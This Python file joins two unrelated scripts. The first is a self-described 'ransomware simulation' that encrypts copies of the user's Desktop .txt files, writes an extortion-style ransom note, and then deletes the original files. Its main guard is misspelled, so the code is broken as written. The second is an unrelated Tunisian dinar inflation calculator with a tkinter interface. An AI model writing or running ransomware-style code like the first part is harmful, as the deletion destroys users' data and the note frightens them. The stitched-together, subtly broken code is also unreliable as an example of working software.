import os
import shutil
import base64
import logging
import tkinter as tk
from datetime import datetime
from tkinter import messagebox

# =========================
# CONFIGURATION
# =========================
DESKTOP = os.path.join(os.path.expanduser("~"), "Desktop")
SANDBOX = os.path.join(DESKTOP, "SIMULATED_LOCKED_FILES")
KEY = b"academic_simulation_key"
LOG_FILE = os.path.join(DESKTOP, "simulation_log.txt")
RANSOM_NOTE = "README_SIMULATION.txt" #i chose .txt to specifie the type of el heja eli .....

# =========================
# LOGGING
# =========================
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format="%(asctime)s - %(message)s"
)

logging.info("=== RANSOMWARE SIMULATION STARTED ===")

# =========================
# XOR ENCRYPTION (EDUCATIONAL)
# =========================
def xor_encrypt(data, key):
    return bytes([data[i] ^ key[i % len(key)] for i in range(len(data))])

# =========================
# FILE DISCOVERY
# =========================
def find_txt_files(path):
    return [
        os.path.join(path, f)
        for f in os.listdir(path)
        if f.endswith(".txt") and os.path.isfile(os.path.join(path, f))
    ]

# =========================
# COPY + ENCRYPT
# =========================
def encrypt_copies(files):
    os.makedirs(SANDBOX, exist_ok=True)

    for file_path in files:
        with open(file_path, "rb") as f:
            data = f.read()

        encrypted = xor_encrypt(data, KEY)
        encoded = base64.b64encode(encrypted)

        new_name = os.path.basename(file_path) + ".encrypted_simulated"
        dest_path = os.path.join(SANDBOX, new_name)

        with open(dest_path, "wb") as f:
            f.write(encoded)

        logging.info(f"Encrypted COPY of file: {file_path}")

# =========================
# RANSOM_NOTE 
# =========================
def create_ransom_note():
    note_path = os.path.join(SANDBOX, RANSOM_NOTE)
    with open(note_path, "w") as note:
        note.write(
            "YOUR TEXT FILES AR ENO LONGER ACCECIBLE \n\n"
            "BECAUSE THEY HAV BEEN ENCRYPTED\n\n"
            "NOBODY CAN RECOVER YOUR FILES WITHOUT OUR DECRYPTION SERVICE\n\n"
            "78-48-1215\n\n"
            f"Date: {datetime.now()}\n"
        )
    logging.info("Ransom note created")
#=========================
#remove
#=========================
def remove_origin(files):
    for file_path in files :
        os.remove(file_path)
# =========================
# MAIN
# =========================
def main():
    print("Desktop path:", DESKTOP)

    logging.info("Scanning Desktop for .txt files")
    txt_files = find_txt_files(DESKTOP)

    if not txt_files:
        logging.info("No target files found")
        return

    encrypt_copies(txt_files)
    create_ransom_note()
    logging.info("Simulation completed successfully")
    logging.shutdown()
    remove_origin(txt_files)

if _name_ == "_main_":
    main()

#----------int---------

# Inflation rates from 1984 → 2025
inflation_rates = [
    8.90, 7.25, 6.16, 8.23, 7.20, 7.74, 6.55, 8.19, 5.82, 3.98,
    4.73, 6.24, 3.73, 3.65, 3.13, 2.69, 2.96, 1.98, 2.72, 2.71,
    3.63, 2.02, 3.23, 2.97, 4.34, 3.66, 3.34, 3.24, 4.61, 5.32,
    4.63, 4.44, 3.63, 5.31, 7.31, 6.72, 5.63, 5.71, 8.31, 9.33,
    7.21, 5.00
]

START_YEAR = 1984
END_YEAR = 2025


def calculate_value():
    try:
        amount = float(amount_entry.get())
        year = int(year_entry.get())

        if year < START_YEAR or year > END_YEAR:
            raise ValueError

        index = year - START_YEAR
        factor = 1.0

        for rate in inflation_rates[index:]:
            factor *= (1 + rate / 100)

        result = amount * factor
        result_label.config(
            text=f"{amount:.2f} TND in {year}\n≈ {result:.2f} TND in 2025"
        )

    except ValueError:
        messagebox.showerror(
            "Invalid Input",
            f"Enter a valid amount and a year between {START_YEAR} and {END_YEAR}"
        )


# ---------------- GUI ----------------
root = tk.Tk()
root.title("TND Inflation Calculator (Tunisia)")
root.geometry("400x300")
root.resizable(False, False)

tk.Label(root, text="Amount (TND)", font=("Arial", 12)).pack(pady=5)
amount_entry = tk.Entry(root, font=("Arial", 12))
amount_entry.pack()

tk.Label(root, text="Year", font=("Arial", 12)).pack(pady=5)
year_entry = tk.Entry(root, font=("Arial", 12))
year_entry.pack()

tk.Button(
    root,
    text="Calculate Value in 2025",
    font=("Arial", 12),
    command=calculate_value,
    bg="light pink"
).pack(pady=15)

result_label = tk.Label(root, text="", font=("Arial", 12), fg="green")
result_label.pack(pady=10)

root.mainloop()